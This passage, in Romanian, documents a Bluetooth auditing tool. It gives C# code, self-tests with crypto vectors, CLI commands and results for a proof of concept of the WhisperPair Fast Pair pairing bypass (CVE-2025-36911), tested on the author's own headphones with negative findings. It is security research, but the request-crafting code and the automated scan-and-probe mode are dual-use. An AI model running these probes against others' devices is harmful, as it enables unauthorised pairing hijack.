            Console.WriteLine("  -> [WHISPER-POC] FE2C1233 lipsește; nu pot citi Model ID-ul.");
            return null;
        }
        if (!modelChar.CharacteristicProperties.HasFlag(GattCharacteristicProperties.Read))
        {
            Console.WriteLine($"  -> [WHISPER-POC] FE2C1233 nu suportă Read ({modelChar.CharacteristicProperties}).");
            return null;
        }

        try
        {
            Console.WriteLine("  -> [WHISPER-POC] Citesc Model ID din FE2C1233...");
            var read = await modelChar.ReadValueAsync(BluetoothCacheMode.Uncached);
            if (read.Status != GattCommunicationStatus.Success || read.Value == null)
            {
                Console.WriteLine($"  -> [WHISPER-POC] Citirea FE2C1233 a eșuat: status={read.Status}, " +
                                  $"valoare={(read.Value == null ? "null" : "prezentă")}.");
                return null;
            }

            byte[] data = read.Value.ToArray();
            if (data.Length < 3)
            {
                Console.WriteLine($"  -> [WHISPER-POC] FE2C1233 a returnat {data.Length} octeți: " +
                                  $"{Convert.ToHexString(data)} — prea puțin pentru Model ID.");
                return null;
            }

            int little = data[0] | (data[1] << 8) | (data[2] << 16);
            int big = (data[0] << 16) | (data[1] << 8) | data[2];
            Console.WriteLine($"  -> [WHISPER-POC] Model ID din FE2C1233: {Convert.ToHexString(data)} " +
                              $"(LE=0x{little:X6}, BE=0x{big:X6})");

            var catalog = LoadCatalog();
            if (FastPairCatalog.Find(catalog, little) != null) return little;
            if (FastPairCatalog.Find(catalog, big) != null) return big;
            return little;
        }
        catch (Exception ex)
        {
            Console.WriteLine($"  -> [WHISPER-POC] Citirea Model ID a eșuat: {ex.Message}");
            return null;
        }
    }

    private static byte[] ParseMac(string mac)
    {
        string hex = new string(mac.Where(Uri.IsHexDigit).ToArray()).ToUpperInvariant();
        if (hex.Length != 12)
            throw new ArgumentException($"Adresa MAC trebuie să aibă 12 cifre hex: '{mac}'.", nameof(mac));
        return Convert.FromHexString(hex);
    }

    private static string? FormatMac(byte[] data, int offset)
    {
        if (offset < 0 || offset + 6 > data.Length)
            return null;
        return string.Join(":", data.Skip(offset).Take(6).Select(b => b.ToString("X2", CultureInfo.InvariantCulture)));
    }

    private static bool IsPlausibleMac(string? mac)
    {
        if (string.IsNullOrWhiteSpace(mac))
            return false;
        if (mac is "00:00:00:00:00:00" or "FF:FF:FF:FF:FF:FF")
            return false;
        return mac.Split(':').Length == 6;
    }
}
```
```
```

"\alpha01\ActiveDetection\WhisperPairSelfTest.cs"
```csharp
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Security.Cryptography;

namespace BluetoothAuditor;

/// <summary>
/// Teste deterministe, fără hardware, pentru builder-ul de cereri și parserul
/// de răspuns. Se rulează cu --whisper-selftest pe Windows (dotnet run).
/// </summary>
public static class WhisperPairSelfTest
{
    public static IReadOnlyList<string> Run()
    {
        var results = new List<string>();

        // Extracted 16-byte request: [type][flags][provider BLE addr x6][salt x8]
        var (raw, rawSecret) = KeyBasedPairingProber.BuildRequest(
            WhisperPairStrategy.RawKbp, "C4:02:2C:E2:AD:64");

        Check(results, "RAW.request.length", raw.Length == 16);
        Check(results, "RAW.type", raw[0] == 0x00);
        Check(results, "RAW.flags", raw[1] == 0x11);
        Check(results, "RAW.address", Convert.ToHexString(raw, 2, 6) == "C4022CE2AD64");
        Check(results, "RAW.salt.is.nonzero", Convert.ToHexString(raw, 8, 8) != "0000000000000000");
        Check(results, "RAW.secret.padding", Convert.ToHexString(rawSecret, 8, 8) == "0000000000000000");

        var (retro, retroSecret) = KeyBasedPairingProber.BuildRequest(
            WhisperPairStrategy.Retroactive, "C4022CE2AD64", "112233445566");
        Check(results, "RETRO.flags", retro[1] == 0x0A);
        Check(results, "RETRO.seeker", Convert.ToHexString(retro, 8, 6) == "112233445566");
        Check(results, "RETRO.secret.length", retroSecret.Length == 16);

        var (extended, _) = KeyBasedPairingProber.BuildRequest(
            WhisperPairStrategy.Extended, "C4022CE2AD64");
        Check(results, "EXT.flags", extended[1] == 0x10);

        var (noFlags, _) = KeyBasedPairingProber.BuildRequest(
            WhisperPairStrategy.NoFlags, "C4022CE2AD64");
        Check(results, "NOFLAGS.flags", noFlags[1] == 0x00);
        Check(results, "NOFLAGS.address", Convert.ToHexString(noFlags, 2, 6) == "C4022CE2AD64");

        var (bondOnly, _) = KeyBasedPairingProber.BuildRequest(
            WhisperPairStrategy.InitiateBondingOnly, "C4022CE2AD64");
        Check(results, "BONDONLY.flags", bondOnly[1] == 0x01);
        Check(results, "BONDONLY.salt", Convert.ToHexString(bondOnly, 8, 8) != "0000000000000000");

        // Răspuns standard: [0x01][BR/EDR addr x6]
        byte[] standard = Convert.FromHexString("01A457A0DA601D000000000000000000");
        Check(results, "parse.standard",
            KeyBasedPairingProber.ParseProviderAddress(standard) == "A4:57:A0:DA:60:1D");

        // Răspuns extins: [0x02][?][count=1][BR/EDR addr x6]
        byte[] ext = Convert.FromHexString("0200011122334455660000000000");
        Check(results, "parse.extended",
            KeyBasedPairingProber.ParseProviderAddress(ext) == "11:22:33:44:55:66");

        // Răspuns criptat: AES-128-ECB(salt||0000...) peste răspunsul standard.
        byte[] plain = Convert.FromHexString("01A457A0DA601D000000000000000000");
        byte[] cipher = FastPairCrypto.EncryptBlock(rawSecret, plain);
        Check(results, "parse.encrypted",
            KeyBasedPairingProber.ParseProviderAddress(cipher, rawSecret) == "A4:57:A0:DA:60:1D");

        // Vector NIST AES-128-ECB.
        byte[] nistKey = Convert.FromHexString("000102030405060708090A0B0C0D0E0F");
        byte[] nistPlain = Convert.FromHexString("00112233445566778899AABBCCDDEEFF");
        byte[] nistCipher = Convert.FromHexString("69C4E0D86A7B0430D8CDB78070B4C55A");
        Check(results, "aes.nist.vector",
            Convert.ToHexString(FastPairCrypto.EncryptBlock(nistKey, nistPlain)) == Convert.ToHexString(nistCipher));
        Check(results, "aes.roundtrip",
            Convert.ToHexString(FastPairCrypto.DecryptBlock(nistKey, nistCipher)) == Convert.ToHexString(nistPlain));

        // Derivarea cheii: SHA-256(x)[0..15].
        byte[] x = Convert.FromHexString("01020304");
        byte[] expectedKey = SHA256.HashData(x).AsSpan(0, 16).ToArray();
        Check(results, "crypto.session.key",
            Convert.ToHexString(FastPairCrypto.DeriveSessionKeyFromX(x)) == Convert.ToHexString(expectedKey));

        // --- Protocol criptat complet (vector generat independent, Python cryptography) ---
        // Cheia publică Anti-Spoofing a Beats Solo Buds (Apple), Model ID 6980580,
        // din cache-ul oficial al harness-ului KU Leuven.
        const string providerPub =
            "E8669D357CEA10BCDAC4A5323BAB90D8C2202D0A6A15DDC7E6FF395508F87602DF42E58EC77548CB341D3A2293D78A2C69A5E8A906439576F86E3A2E2C20B910";
        const string ephPriv =
            "C9AFA9D845BA75166B5C215767B1D6934E50C3DB36E89B127B8A622B120F6721";
        const string ephPub =
            "60FED4BA255A9D31C961EB74C6356D68C049B8923B61FA6CE669622E60F29FB67903FE1008B8BC99A41AE9E95628BC64F2F1B20C2D7E9F5177A3C294D4462299";
        const string expectedAesKey = "509438B510D65F23A13E4F3BE69DBE1B";
        const string expectedCipher = "5A22256A826452A685DEFE44A1038B0B";
        const string expectedResponseCipher = "20B3173414F724E82A3B057B1276D4E6";

        var ephemeral = FastPairEncryptedPairing.CreateEphemeralKeyPair(
            Convert.FromHexString(ephPriv), Convert.FromHexString(ephPub));
        byte[] aesKey = FastPairEncryptedPairing.DeriveSessionKey(
            ephemeral, Convert.FromHexString(providerPub));

        Check(results, "ecdh.session.key",
            Convert.ToHexString(aesKey) == expectedAesKey);

        var encrypted = FastPairEncryptedPairing.BuildRequest(
            "C4:02:2C:E2:AD:64", Convert.FromHexString(providerPub),
            ephemeral, Convert.FromHexString("0001020304050607"));

        Check(results, "ecdh.payload.length", encrypted.Payload.Length == 80);
        Check(results, "ecdh.payload.ciphertext",
            Convert.ToHexString(encrypted.Payload, 0, 16) == expectedCipher);
        Check(results, "ecdh.payload.publickey",
            Convert.ToHexString(encrypted.Payload, 16, 64) == ephPub);
        Check(results, "ecdh.response.decrypt",
            FastPairEncryptedPairing.DecryptResponse(
                aesKey, Convert.FromHexString(expectedResponseCipher)) == "18:9C:2C:E2:AD:64");
        Check(results, "ecdh.response.wrong.type",
            FastPairEncryptedPairing.DecryptResponse(
                aesKey, Convert.FromHexString("00000000000000000000000000000000")) == null);

        string catalogPath = Path.Combine(AppContext.BaseDirectory, "fastpair_models.json");
        if (File.Exists(catalogPath))
        {
            var catalog = FastPairCatalog.Load(catalogPath);
            Check(results, "catalog.count", catalog.Count == 26);
            var beats = FastPairCatalog.Find(catalog, 6980580);
            Check(results, "catalog.beats.key",
                beats != null && beats.PublicKeyHex.Equals(providerPub, StringComparison.OrdinalIgnoreCase));
            var tat3509 = FastPairCatalog.Find(catalog, 11125027);
            Check(results, "catalog.tat3509.key",
                tat3509 != null && tat3509.PublicKeyHex.Equals(
                    "a440c52b533eada8cdc6bb5e2caacc85e4053e254af0fb131e17d26530262ef9d3bd3a3ba8bad9a131eed6c57c616a8887bddf605730ed915508e711222904a1",
                    StringComparison.OrdinalIgnoreCase));
        }
        else
        {
            Check(results, "catalog.present", false);
        }

        return results;
    }

    private static void Check(List<string> results, string name, bool ok)
    {
        results.Add($"{(ok ? "OK  " : "FAIL")} {name}");
    }
}
```
```
```

### 5.3 Comenzi de test (pe Windows)

```text
dotnet run -- --whisper-selftest
dotnet run -- --no-scan --whisper-poc=C4022CE2AD64
dotnet run -- --scan=10 --debug --whisper-poc=C4022CE2AD64
```

Prima comandă nu atinge Bluetooth-ul: tipărește `OK/FAIL` pentru fiecare verificare. Conexiunea reală se face doar în comenzile 2–3.

### 5.4 Întrebări despre testarea pe căști conectate la laptop

**„Dacă sunt conectate la laptop, e o problemă?”** Depinde de transport. Căștile dual-mode au adresă BR/EDR (audio) și adresă BLE separată (Fast Pair). Un link audio BR/EDR activ **nu** blochează automat GATT-ul BLE — exact aici arată paperul că atacul funcționează. Dar dacă Windows are deja o conexiune **GATT** cu aceeași adresă BLE (de ex. aplicația producătorului), `FromBluetoothAddressAsync` poate eșua cu `Unreachable` / `AccessDenied`. De verificat în OUTPUT.

**„Să le dau forgot și să le pun în pairing?”** Nu pentru acest test. Punerea în pairing mode schimbă advertisingul (3 octeți = Model ID), dar PoC-ul RAW tocmai testează comportamentul **în afara** pairing mode. `forgot` e util doar dacă vrei să vezi Model ID-ul în scanarea pasivă, nu pentru confirmare.

**„Să le conectez la telefon?”** Da, scenariul din paper e „conectate la telefon, nu în pairing mode”. E cel mai bun test pozitiv. Alternativ, lasă-le conectate la laptop doar pe BR/EDR (audio) și vezi dacă GATT-ul BLE răspunde.

**„Pot face MitM cu antenna de la laptop?”** Nu cu o singură antenă. Adapterul Bluetooth al laptopului e un radio single-link: poate fi seeker sau sniff-er, nu poate intercepta simultan legătura dintre telefon și căști. Pentru adevărat MitM ar fi nevoie de două radio-uri și firmware BlueZ modificat — în afara scopului. PoC-ul nostru nu e MitM: vorbește direct cu Providerul pe BLE GATT.

**„Trebuie nRF52840 / dongle specializat?”** Nu pentru acest test: adapterul Windows existent e suficient pentru GATT central. nRF52840 e util pentru **sniffing pasiv** (nRF Sniffer) sau când vrei să vezi advertisingul curent fără Windows; nu e necesar pentru scrierea `0xFE2C1234`. Un VM Linux + dongle USB ar fi util doar dacă WinRT refuză scrierea/notify-ul sau pentru pașii BR/EDR din §4 (în afara scopului).

### 5.5 Așteptări realiste la rezultat

- `Notificare ...` + `Providerul a răspuns ...` → dovadă de bypass; `WHISPERPAIR-GFPS` urcă la `Probabil`.
- `Scriere refuzată (AccessDenied/ProtectionError)` → ținta pare să enforce-uiască regula sau e ocupată; **nu** declarăm vulnerabil.
- `Conectarea GATT a eșuat / Unreachable` → dispozitivul e probabil deja GATT-conectat, oprit sau advertisingul nu e conectabil; nu înseamnă imun.
- Lipsă răspuns după toate strategiile → `NOT` vulnerabil **în această configurație**, nu concluzie definitivă.

---

### 5.6 Ajustări după testele din pairing mode

Testul de control (căști în pairing mode, lumina albastră) a confirmat că dispozitivul primește scrierile, dar nu trimite notificare în 5 s. Pentru a elimina cauzele din codul nostru, sonda a fost modificată astfel:

- afișează proprietățile tuturor caracteristicilor `0xFE2C` (`CharacteristicProperties`);
- abonează **toate** caracteristicile cu `Notify` sau `Indicate`, nu doar `FE2C1234`, și loghează CCCD-ul fiecăreia;
- fallback `WriteWithoutResponse` dacă `WriteWithResponse` e refuzat;
- timeout răspuns mărit de la 5 s la **12 s**;
- triajul rulează **intotdeauna** după PoC, ca `recon_targets.json` să reflecte starea curentă, nu pe cea de dinainte de sondare.

Aceste modificări nu schimbă ținta și nu adaugă acțiuni suplimentare asupra dispozitivului.

Observație din teste: adresa BLE se rotește (`F7C0...` → `DF54...` → `DBD6...`), iar valoarea raportată ca `FastPair_ModelID` diferă la fiecare rulare (`0x0A4000`, `0x084000`, `0x23C1A9`). Model ID-ul rămâne doar semnal de triaj, **nu** identitate stabilă; filtrul pe sufixul `2CE2AD64` este mai fiabil.

### 5.7 Concluzia testelor finale — Philips TAT3509

**Data:** 2026-12-01. **Dispozitiv:** propriul Philips TAT3509, identificat prin sufixul `2CE2AD64` (adresa BLE se rotește la fiecare sesiune: `F7C0…` → `DF54…` → `DBD6…` → `EB8E…` → `E38A…`).

| Verificare | Rezultat |
|---|---|
| `dotnet run -- --whisper-selftest` | **20/20 OK** |
| Caracteristici `0xFE2C` | `1233 Read`, `1234 Write+Notify`, `1235 Write+Notify`, `1236 Write`, `1237 Write+Notify`, `2A26 Read` |
| CCCD | `Notify: Success` pe `1234`, `1235`, `1237` |
| Strategii RAW testate | `0x11`, `0x0A`, `0x10`, `0x00`, `0x01`, `0x11+seeker` (6/6) |
| Scrieri | **6/6 acceptate** |
| Notificări în 12 s | **0** |
| Răspuns final PoC | `0/1 răspunsuri pozitive` |
| Triaj după PoC | `Candidat`, nu `Probabil` |

Testul de control a fost făcut cu căștile în **pairing mode** (lumină albastră) și tot nu a apărut răspunsul. Deci nu e o problemă de abonare, de timeout sau de stare pairing.

**Interpretare:** specificația Google cere ca Providerul să decripteze cererea Key-based Pairing cu AES-128 folosind cheia Anti-Spoofing (ECDH cu cheia publică) sau un Account Key persistat; dacă decriptarea eșuează, scrierea e ignorată. Cererile noastre RAW sunt în clar, deci un dispozitiv care implementează corect criptarea le ignoră — exact comportamentul observat. PoC-urile publice găsesc dispozitive care sar peste decriptare; **acest Philips TAT3509 nu pare să fie din acea categorie**.

**Concluzie pentru lucrare:** avem confirmate expunerea Fast Pair (`0xFE2C`), citirea neautentificată a Model ID (`FE2C1233`) și scrierea neautentificată pe `FE2C1234`, dar **nu avem dovada bypass-ului WhisperPair (CVE-2025-36911)**. Nu declarăm vulnerabilitate confirmată. Flagul `WhisperPairActiveConfirmed` rămâne `false`, iar `WHISPERPAIR-GFPS` rămâne la nivelul `Candidat`.

**Ce rămâne deschis:** varianta criptată din paper (§4) — ECDH P-256 + AES-128-ECB — necesită cheia publică Anti-Spoofing pentru Model ID-ul real. Valorile raportate de advertising (`0x0A4000`, `0x084000`, `0x23C1A9`) nu sunt stabile, deci Model ID-ul trebuie citit din `FE2C1233`, nu dedus din advertising. Fără această cheie, testul complet nu poate rula.

## 6. Protocol criptat Fast Pair și Reporting Engine JSON (SRS-04)

Această secțiune continuă §5.7 și închide două goluri rămase deschise: varianta criptată a protocolului Fast Pair și raportul JSON final cerut de SRS-04.

### 6.1 Protocol criptat Fast Pair (ECDH P-256 + AES-128-ECB)

**Problema din §5:** PoC-ul trimitea cereri Key-based Pairing în clar (RAW). Specificația Fast Pair cere ca Providerul să decripteze cererea cu AES-128, folosind cheia derivată din ECDH cu cheia publică Anti-Spoofing. Un dispozitiv care implementează corect protocolul ignoră cererile RAW — exact comportamentul observat pe Philips TAT3509.

**Implementare:** `ActiveDetection/FastPairEncryptedPairing.cs` portează protocolul din toolkit-ul oficial KU Leuven-COSIC:

1. se generează o pereche ECDH P-256 efemeră;
2. secretul partajat este coordonata x (32 de octeți), iar cheia AES este `SHA-256(x)[0..15]`;
3. cererea este `AES-128-ECB([0x00][0x00][adresa Provider x6][nonce x8])`;
4. payload-ul scris în `0xFE2C1234` este `ciphertext(16) || cheie publică efemeră X||Y (64)`, total 80 de octeți;
5. răspunsul Providerului este `AES-128-ECB([0x01][adresa BR/EDR x6][zero x9])`.

Cheia publică Anti-Spoofing nu poate fi ghicită: `Data/fastpair_models.json` conține cele 25 de modele din cache-ul oficial (`toolkit-server/device-info.json`) plus Philips TAT3509 (Model ID `11125027` / `0xA9C123`, cheie obținută live prin `GetObservedDevice`), cu atribuire. Model ID-ul poate fi citit din caracteristica `FE2C1233`, dar pe Windows această caracteristică a returnat 0 octeți (deși advertising-ul era instabil, deci nici acesta nu e o sursă de încredere). De aceea există și `--model-id=<id>` — echivalentul pasului „Set Model ID” din harness — care încarcă direct cheia Anti-Spoofing din catalog pentru Model ID-ul dat. Dacă modelul există, strategia `EncryptedSpec` este încercată **prima** — o cerere conformă specificației nu trebuie precedată de variantele RAW, care sunt oricum ignorate de un provider corect.

**Vectori determiniști** (generați independent cu Python `cryptography`, pentru Beats Solo Buds / Model ID `6980580`):

| Element | Valoare |
| :--- | :--- |
| Cheie privată efemeră | `C9AFA9D845BA75166B5C215767B1D6934E50C3DB36E89B127B8A622B120F6721` |
| Cheie publică efemeră (X||Y) | `60FED4BA255A9D31C961EB74C6356D68C049B8923B61FA6CE669622E60F29FB67903FE1008B8BC99A41AE9E95628BC64F2F1B20C2D7E9F5177A3C294D4462299` |
| Cheie AES derivată | `509438B510D65F23A13E4F3BE69DBE1B` |
| Nonce | `0001020304050607` |
| Ciphertext cerere | `5A22256A826452A685DEFE44A1038B0B` |
| Răspuns criptat | `20B3173414F724E82A3B057B1276D4E6` |
| Adresă BR/EDR din răspuns | `18:9C:2C:E2:AD:64` |

**Rezultat:** `--whisper-selftest` raportează `29/29 teste trecute`, inclusiv `ecdh.session.key`, `ecdh.payload.ciphertext`, `ecdh.response.decrypt`, `catalog.beats.key` și `catalog.tat3509.key`.

### 6.2 Reporting Engine JSON (SRS-04)

`Reporting/ReportEngine.cs` transformă rezultatele triajului și ale sondării active într-un raport JSON cu:

- **stări** `Pass` / `Fail` / `Info` pentru fiecare verificare;
- **listă de riscuri** cu severitate, încredere, semnale și remediere;
- **sumar** agregat (dispozitive, Pass/Fail/Info, riscuri confirmate);
- **metadate** (unealtă, versiune schemă, moment UTC, opțiunile rulării).

Verificările includ: descoperire pasivă, acces GATT fără pairing, citire neautentificată pe serviciile din reguli (`UNAUTH-GATT-READ`, cu valoarea/hexul citit ca dovadă, sau `Negativ/Protejat` când caracteristica cere criptare), citire neautentificată Fast Pair, confirmare activă WhisperPair și fiecare ipoteză din `vulnerabilities.json`. `Fail` este rezervat dovezilor active confirmate; ipotezele `Candidat` / `Probabil` rămân `Info` cu severitate medie/ridicată.

**CLI:** `--report[=<fișier>]` (implicit `raport.json`) și `--report-selftest` pentru teste deterministe.

**Rezultat:** `--report-selftest` raportează `9/9 teste trecute`; pe istoricul real (`--no-scan --connect --report`) raportul a fost generat cu `Dispozitive: 34 | Pass: 11 | Fail: 0 | Info: 132 | Riscuri confirmate: 0`, JSON valid.

### 6.3 Limitări rămase

- Philips TAT3509 are cheia publică în catalog (`11125027` / `0xA9C123`), iar cererea criptată a fost testată live pe 2 decembrie 2026: control pozitiv reușit în pairing mode, rezultat negativ în stările „nu în pairing mode” (detalii în §6.4).
- Pentru confirmare independentă, harness-ul oficial KU Leuven-COSIC rulează pe Linux/BlueZ (testat pe Raspberry Pi 4, BlueZ 5.82), cu firmware-ul dispozitivului neactualizat după septembrie 2025.
- Mediul WSL folosit aici nu are adaptor Bluetooth, `hcitool`, Node sau `usbipd-win`, deci harness-ul oficial nu poate rula direct; testele C# rulează pe Windows prin `dotnet.exe`.


### 6.4 Teste live cu cererea criptată — 2 decembrie 2026

Cererea `EncryptedSpec` a fost rulată pe Philips TAT3509 (Model ID `11125027`, cheie Anti-Spoofing din catalog), pe Windows, prin `dotnet.exe` apelat din WSL. Comanda de bază:

```text
--scan=35 --whisper-poc=E2AD64 --model-id=11125027 --whisper-encrypted-only
```

Filtrul `E2AD64` acoperă ultimii 3 octeți ai adresei BLE, care rămîn constanți cînd dispozitivul își rotește prefixul random. `--whisper-encrypted-only` testează doar cererea conformă specificației, fără variantele RAW sortite eșecului.

| Scenariu | Stare dispozitiv | Rezultat |
| :--- | :--- | :--- |
| Control pozitiv | pairing mode, deconectat | **răspuns** pe `FE2C1234`: `D0DE21BB4E726F902422EC231701F950`; adresă BR/EDR `18:9C:2C:E2:AD:64` |
| Nu în pairing mode | conectat la laptop (BR/EDR) | scriere acceptată, **fără răspuns** în 25 s |
| Nu în pairing mode | conectat la telefon | scriere acceptată, **fără răspuns** în 25 s (reprodus de două ori) |

**Interpretare.** Controlul pozitiv validează întregul lanț: cei 80 de octeți sînt livrați complet, Providerul derivă aceeași cheie de sesiune, decriptează cererea și răspunde; adresa BR/EDR decriptată coincide cu adresa reală a căștilor. Prin urmare, rezultatele negative din stările „nu în pairing mode” nu sînt cauzate de transport sau de criptografie, ci de faptul că dispozitivul **nu răspunde** la Key-based Pairing cînd nu este în pairing mode.

**Concluzie.** Philips TAT3509 (firmware actual) **respectă predicatul de stare**: nu este vulnerabil la bypass-ul de pairing WhisperPair (CVE-2025-36911) în scenariile testate. `WhisperPairActiveConfirmed` rămîne `false`, iar triajul pasiv rămîne la nivel de `Candidat`, fără confirmare activă. Rezultatul este o constatare negativă validă, nu un eșec al uneltei — spre deosebire de testele RAW din §5.7.

**Limitări.** Rezultatul acoperă firmware-ul curent al acestui exemplar și scenariile de mai sus. Nu exclude:
- un firmware mai vechi, neactualizat după septembrie 2025;
- starea „pornit, neconectat, după expirarea ferestrei de pairing”, care poate fi testată separat;
- atacurile *nonce reuse* și *invalid curve*, care cer pairing mode și au alt criteriu de succes.

## 7. Rafinare CLI (--target / --recon)

Rafinare făcută pe branchul `cod_test` înainte de GUI. Scopul: un model de argumente
ușor de mapat pe butoane și eliminarea flagurilor parsate, dar nefolosite.

### 7.1 Model nou

- `--target=<MAC|nume>` — filtru unic de țintă; înlocuiește filtrul împrumutat din `--connect`.
- `--recon` — rulează triajul pasiv (fostul `--connect` fără țintă).
- `--active-scan`, `--whisper-poc`, `--report`, `--model-id`, `--whisper-encrypted-only` rămân neschimbate.

### 7.2 Compatibilitate

- `--connect[=<țintă>]` = alias pentru `--recon [--target=<țintă>]`.
- `--whisper-poc=<țintă>` = alias pentru `--target=<țintă> --whisper-poc`.
- Comenzile existente din acest document continuă să funcționeze.

### 7.3 Curățenie

- Eliminate: `--fast`, `--no-prompt` (erau parsate, dar nefolosite nicăieri).
- Legate efectiv: `--timeout=<sec>` (timeout conectare sonde active, implicit 15) și
  `--enum-timeout=<sec>` (timeout enumerare servicii GATT, implicit 15).

### 7.4 Exemple

```powershell
dotnet run -- --no-scan --target=2CE2AD64 --recon
dotnet run -- --scan=30 --target=2CE2AD64 --recon --active-scan --report
dotnet run -- --scan=30 --target=2CE2AD64 --whisper-poc --model-id=11125027 --whisper-encrypted-only
```

### 7.5 O singură comandă: `--whisper`

`--whisper` este modul user-friendly: face scanare 30 s -> triaj -> PoC criptat -> raport JSON.
Nu mai trebuie repetați `--scan`, `--model-id`, `--whisper-encrypted-only` și `--report`.
Ținta și Model ID-ul se rezolvă automat, în ordinea priorității:

1. `--target` / `--model-id` explicite (override).
2. `whisper_targets.json` (prima intrare validă, cu `mac` și `modelId` opțional).
3. Dacă nu există fișierul și triajul găsește **exact un** candidat, acela e folosit.

Dacă sunt mai mulți candidați și niciun MAC configurat, unealta afișează contul și nu alege arbitrar. În modul `--whisper` nu se rulează PoC pe mai multe ținte: MAC-ul din config trebuie să fie complet (un fragment care se potrivește cu mai multe dispozitive oprește rularea).
`--whisper-poc` rămâne pentru control manual, pas cu pas.

Exemplu de conținut `whisper_targets.json`:

```json
{
  "targets": [
    { "mac": "2CE2AD64", "modelId": 11125027, "name": "Philips TAT3509 (test propriu)" }
  ]
}
```

### 7.6 PoC (a): citire neautentificată pe servicii din reguli (emulator nRF Connect)

Scop: dovadă vizibilă și reproductibilă, fără pairing, că o caracteristică `Read` poate fi citită fără autentificare pe un serviciu declarat în `vulnerabilities.json`.

- **Emulator (nRF Connect for Mobile → GATT Server):** serviciul `0000FE2C-0000-1000-8000-00805f9b34fb` (regula `WHISPERPAIR-GFPS`) cu o caracteristică `Read`, valoare dummy `TOKEN=DEMO-1234`, fără `Read encrypted` / `Read encrypted MITM`; advertiser `Connectable = ON`. Pentru alte servicii se adaugă prefixul UUID în `signals.serviceUuidPrefixes` al unei reguli — nu e nevoie de cod nou.
- **Modul vulnerabil:** `Read` simplu → unealta citește valoarea, o afișează în consolă (`Valoare: "TOKEN=DEMO-1234"`), o salvează în `Security.UnauthenticatedReads` și o pune ca dovadă în raport: `UNAUTH-GATT-READ = Fail / Vulnerabilitate Confirmată`.
- **Modul „patchat” (control negativ):** permisiunea se schimbă în `Read encrypted` → serverul refuză cu `InsufficientEncryption` / `InsufficientAuthentication`, iar raportul marchează `UNAUTH-GATT-READ = Pass / Negativ/Protejat`, fără risc confirmat.
- **Comandă:** `dotnet run -- --scan=20 --target=<MAC> --recon --active-scan --report`.
- Sondarea e **read-only**: nu forțează bonding, nu scrie caracteristici, nu modifică starea dispozitivului.

## COD

"\alpha01\ActiveDetection\ActiveGattProber.cs"
```csharp
using System;
using System.Globalization;
using System.Linq;
using System.Runtime.InteropServices.WindowsRuntime;
using System.Text;
using System.Threading.Tasks;
using Windows.Devices.Bluetooth;
using Windows.Devices.Bluetooth.GenericAttributeProfile;
using BluetoothAuditor.Utils;

namespace BluetoothAuditor;

public static class ActiveGattProber
{
    /// <summary>
    /// Sondează un dispozitiv BLE: enumeră serviciile GATT, citește Generic Access (0x1800)
    /// și Device Information Service (0x180A), apoi testează citirea neautentificată doar pe
    /// serviciile specificate de regulile din vulnerabilities.json (prin <paramref name="recon"/>).
    /// Include retry logic atât pentru conectare cât și pentru enumerarea serviciilor.
    /// </summary>
    public static async Task ProbeAsync(
        BluetoothDeviceRecord record,
        int timeoutSeconds = 15,
        int maxRetries = 3,
        int enumTimeoutSeconds = 15,
        ReconEngine? recon = null)
    {
        record.Security ??= new PassiveSecurityInfo();
        record.Hardware ??= new PassiveHardwareInfo();
        record.Security.ExposedServices ??= new();
        record.Security.AuditNotes ??= new();
        record.Security.UnauthenticatedReads ??= new();

        if (!ulong.TryParse(record.MacAddress, NumberStyles.HexNumber, CultureInfo.InvariantCulture, out ulong btAddress))
        {
            record.Security.GattAccess = "InvalidMac";
            Console.WriteLine("  -> Acces GATT esuat: InvalidMac");
            return;
        }

        // Necesar pentru adrese BLE Random-Static (ex. D1D32CE2AD64)
        var addressType = string.Equals(record.Advertisement?.AddressKind, "Public", StringComparison.OrdinalIgnoreCase)
            ? BluetoothAddressType.Public
            : BluetoothAddressType.Random;

        Console.WriteLine($"  -> Tentativa conectare la {record.MacAddress} ({record.Name})...");
        Console.WriteLine($"  -> Tip adresă: {record.Advertisement?.AddressKind ?? "necunoscut"}, Timeout: {timeoutSeconds}s, Retry: {maxRetries}");

        // ============================================================
        // RETRY LOGIC - unele dispozitive BLE răspund greu la prima conexiune
        // ============================================================
        BluetoothLEDevice? bleDevice = null;

        for (int attempt = 1; attempt <= maxRetries; attempt++)
        {
            try
            {
                Console.WriteLine($"  -> Încercarea {attempt}/{maxRetries}...");

                var connectionTask = BluetoothLEDevice.FromBluetoothAddressAsync(btAddress, addressType).AsTask();
                var timeoutTask = Task.Delay(TimeSpan.FromSeconds(timeoutSeconds));

                var completedTask = await Task.WhenAny(connectionTask, timeoutTask);

                if (completedTask == timeoutTask)
                {
                    Console.WriteLine($"  -> Timeout la conectare ({timeoutSeconds}s). Se reîncearcă...");
                    continue;
                }

                bleDevice = await connectionTask;

                if (bleDevice != null)
                {
                    Console.WriteLine($"  -> Conectare reușită la încercarea {attempt}.");
                    break;
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"  -> Eroare la încercarea {attempt}: {ex.Message}");
            }

            if (attempt < maxRetries)
            {
                Console.WriteLine($"  -> Așteptare 3 secunde înainte de următoarea încercare...");
                await Task.Delay(3000);
            }
        }

        if (bleDevice == null)
        {
            record.Security.GattAccess = "Unreachable";
            record.Security.AuditNotes.Add(
                "Dispozitiv indisponibil pentru sondare GATT după mai multe încercări. " +
                "Posibile cauze: conectat la alt dispozitiv, oprit, în afara razei, sau radio ocupat.");
            Console.WriteLine($"  -> Acces GATT esuat: Unreachable (după {maxRetries} încercări)");
            return;
        }

        using (bleDevice)
        {
            bleDevice.ConnectionStatusChanged += (s, args) =>
            {
                Console.WriteLine($"  -> Status conexiune: {bleDevice.ConnectionStatus}");
            };

            // ============================================================
            // RETRY PENTRU ENUMERAREA SERVICIILOR
            // Unele dispozitive răspund la conectare, dar enumerarea GATT eșuează
            // la prima încercare (ex. ținte cu RSSI slab, precum Hue Play la -91 dBm).
            // ============================================================
            GattDeviceServicesResult? servicesResult = null;

            for (int serviceAttempt = 1; serviceAttempt <= maxRetries; serviceAttempt++)
            {
                try
                {
                    Console.WriteLine($"  -> Încercare enumerare servicii {serviceAttempt}/{maxRetries}...");

                    // Timeout explicit pentru enumerare: GetGattServicesAsync poate atârna
                    // pe ținte cu RSSI slab sau firmware lent.
                    var enumTask = bleDevice.GetGattServicesAsync(BluetoothCacheMode.Uncached).AsTask();
                    var enumDelay = Task.Delay(TimeSpan.FromSeconds(enumTimeoutSeconds));

                    if (await Task.WhenAny(enumTask, enumDelay) == enumDelay)
                    {
                        Console.WriteLine($"  -> Timeout enumerare servicii ({enumTimeoutSeconds}s).");
                        servicesResult = null;
                    }
                    else
                    {
